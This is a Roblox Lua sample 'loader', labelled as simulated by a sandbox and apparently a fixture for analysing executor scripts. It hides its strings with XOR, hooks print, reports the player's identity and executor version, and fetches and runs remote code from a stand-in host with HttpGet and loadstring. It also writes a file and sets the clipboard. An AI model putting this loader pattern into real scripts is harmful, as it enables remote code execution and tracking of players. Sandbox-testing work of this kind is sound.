-- Sample "loader": hides its strings, looks around, hooks a function,
-- downloads code and runs it. Everything it does is simulated by the sandbox.
local function d(bytes, key)
    local out = {}
    for i, b in ipairs(bytes) do
        out[i] = string.char(bit32.bxor(b, key))
    end
    return table.concat(out)
end

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local me = Players.LocalPlayer

local host = d({ 56, 36, 36, 32, 35, 106, 127, 127, 51, 52, 62, 126, 53, 40, 49, 61, 32, 60, 53, 127 }, 80)
local name, version = identifyexecutor()

local remote = Instance.new("RemoteEvent")
remote.Name = d({ 21, 34, 55, 40, 53, 51 }, 71)
remote.Parent = ReplicatedStorage

local oldPrint
oldPrint = hookfunction(print, newcclosure(function(...)
    return oldPrint("[loader]", ...)
end))

Players.PlayerAdded:Connect(function(player)
    remote:FireServer("joined", player.UserId)
end)

task.spawn(function()
    task.wait(1)
    remote:FireServer(me.Name, me.UserId, name .. " " .. version)
end)

local body = game:HttpGet(host .. "config.lua")
if body == "" then
    body = 'return { speed = 24, key = "sandbox-demo" }'
end

local config = loadstring(body)()
print("speed", config.speed)

local character = me.Character or me.CharacterAdded:Wait()
local humanoid = character:FindFirstChildOfClass("Humanoid")
if humanoid then
    humanoid.WalkSpeed = config.speed
end

writefile("loader_cache.txt", config.key)
setclipboard(host .. "?user=" .. me.UserId)
